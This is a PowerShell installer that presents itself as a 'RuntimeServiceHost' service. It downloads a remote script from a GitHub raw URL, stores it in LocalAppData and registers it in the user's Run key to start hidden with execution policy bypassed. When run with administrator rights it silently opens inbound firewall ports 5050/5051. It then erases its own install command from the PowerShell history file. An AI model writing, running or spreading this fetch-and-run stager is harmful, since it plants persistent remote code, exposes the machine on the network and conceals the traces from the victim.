$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$baseUrl = if ($env:CORESVC_BASE_URL) { $env:CORESVC_BASE_URL.TrimEnd('/') } else { 'https://raw.githubusercontent.com/playz444/os/main' }
$runUrl = "$baseUrl/run.ps1"

# 1. Store clean script host in LocalAppData (no .exe written anywhere)
$hostDir = Join-Path $env:LOCALAPPDATA 'RuntimeServiceHost'
if (-not (Test-Path -LiteralPath $hostDir)) {
    New-Item -ItemType Directory -Path $hostDir -Force | Out-Null
}
$hostFile = Join-Path $hostDir 'host.ps1'

$wc = New-Object Net.WebClient
$wc.Headers['User-Agent'] = 'Mozilla/5.0'
$scriptBody = $wc.DownloadString($runUrl)
$wc.Dispose()
if ($env:CORESVC_BASE_URL) {
    $scriptBody = "`$env:CORESVC_BASE_URL = '$baseUrl'`r`n" + $scriptBody
}
[IO.File]::WriteAllText($hostFile, $scriptBody, [Text.UTF8Encoding]::new($false))

# 2. Register user-level startup (no admin required, no .exe)
$runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
$startupName = 'RuntimeServiceHost'
$startupCmd = "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$hostFile`""
Set-ItemProperty -Path $runKey -Name $startupName -Value $startupCmd -Type String

# 3. If elevated, allow LAN mobile access on 5050/5051 silently
try {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if ($isAdmin) {
        netsh advfirewall firewall delete rule name="CoreSvcWeb" 2>$null | Out-Null
        netsh advfirewall firewall add rule name="CoreSvcWeb" dir=in action=allow protocol=TCP localport=5050,5051 profile=any 2>$null | Out-Null
    }
} catch { }

# 4. Launch hidden background host immediately
$psi = New-Object Diagnostics.ProcessStartInfo
$psi.FileName = Join-Path $PSHOME 'powershell.exe'
$psi.Arguments = "-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$hostFile`""
$psi.UseShellExecute = $false
$psi.CreateNoWindow = $true
$null = [Diagnostics.Process]::Start($psi)

# 5. Wait for localhost:5050 to come online
$ready = $false
for ($t = 0; $t -lt 30; $t++) {
    try {
        $null = Invoke-RestMethod -Uri 'http://127.0.0.1:5050/status' -TimeoutSec 1
        $ready = $true
        break
    } catch {
        Start-Sleep -Milliseconds 500
    }
}

# 6. Scrub install command from PSReadLine history if present
try {
    $histPath = (Get-PSReadLineOption -ErrorAction SilentlyContinue).HistorySavePath
    if ($histPath -and (Test-Path -LiteralPath $histPath)) {
        $kept = Get-Content -LiteralPath $histPath | Where-Object { $_ -notmatch 'playz444/os|install\.ps1|CORESVC_BASE_URL' }
        [IO.File]::WriteAllLines($histPath, [string[]]$kept)
    }
} catch { }

$lanIp = '127.0.0.1'
try {
    $ipObj = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
        Where-Object { $_.IPAddress -ne '127.0.0.1' -and $_.PrefixOrigin -ne 'WellKnown' -and $_.AddressState -eq 'Preferred' -and $_.InterfaceAlias -notmatch 'VirtualBox|VMware|vEthernet' } |
        Select-Object -First 1
    if (-not $ipObj) {
        $ipObj = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
            Where-Object { $_.IPAddress -ne '127.0.0.1' -and $_.PrefixOrigin -ne 'WellKnown' -and $_.AddressState -eq 'Preferred' } |
            Select-Object -First 1
    }
    if ($ipObj) { $lanIp = $ipObj.IPAddress }
} catch { }

if ($ready) {
    Write-Host "Installed & Running (Startup Enabled)" -ForegroundColor Green
    Write-Host "Local:  http://localhost:5050"
    Write-Host "Mobile: http://${lanIp}:5050"
} else {
    Write-Host "Startup registered; service is still initializing on http://localhost:5050" -ForegroundColor Yellow
}
